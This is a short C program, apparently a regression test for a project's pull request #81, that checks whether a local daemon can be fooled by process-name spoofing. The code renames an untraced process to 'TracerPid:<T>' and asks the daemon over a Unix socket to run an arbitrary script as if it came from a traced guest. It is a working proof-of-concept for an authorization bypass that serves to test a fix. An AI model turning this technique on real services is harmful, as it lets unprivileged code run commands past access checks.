// spoof.c <sock> <T> <script> — end-to-end check of the comm spoof (PR #81): an UNTRACED native process names
// itself "TracerPid:<T>" (prctl PR_SET_NAME) and asks the daemon to run <script> as if it were a guest of tracer T.
// Prints every reply line. A vulnerable daemon answers "pid N" and runs the script; a fixed one answers "rc 125".
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/socket.h>
#include <sys/un.h>
#include <sys/prctl.h>
int main(int argc,char**argv){
  if(argc!=4) return 2;
  char name[16]; snprintf(name,sizeof name,"TracerPid:%s",argv[2]); prctl(PR_SET_NAME,name,0,0,0);
  int s=socket(AF_UNIX,SOCK_STREAM,0); struct sockaddr_un a={.sun_family=AF_UNIX}; strncpy(a.sun_path,argv[1],sizeof a.sun_path-1);
  if(connect(s,(void*)&a,sizeof a)){ perror("connect"); return 3; }
  static char buf[4096]; int n=0; n+=sprintf(buf+n,"%s",argv[2])+1; n+=sprintf(buf+n,"/")+1; n+=sprintf(buf+n,"%s",argv[3])+1; n+=sprintf(buf+n,"0")+1;
  struct iovec iov={buf,n}; char cb[CMSG_SPACE(2*sizeof(int))]; memset(cb,0,sizeof cb);
  struct msghdr m={.msg_iov=&iov,.msg_iovlen=1,.msg_control=cb,.msg_controllen=sizeof cb};
  struct cmsghdr*c=CMSG_FIRSTHDR(&m); c->cmsg_level=SOL_SOCKET; c->cmsg_type=SCM_RIGHTS; c->cmsg_len=CMSG_LEN(2*sizeof(int)); int fds[2]={1,2}; memcpy(CMSG_DATA(c),fds,sizeof fds);
  if(sendmsg(s,&m,0)<0){ perror("sendmsg"); return 4; }
  char r[256]; ssize_t k; while((k=read(s,r,sizeof r-1))>0){ r[k]=0; fputs(r,stdout); }
  return 0; }
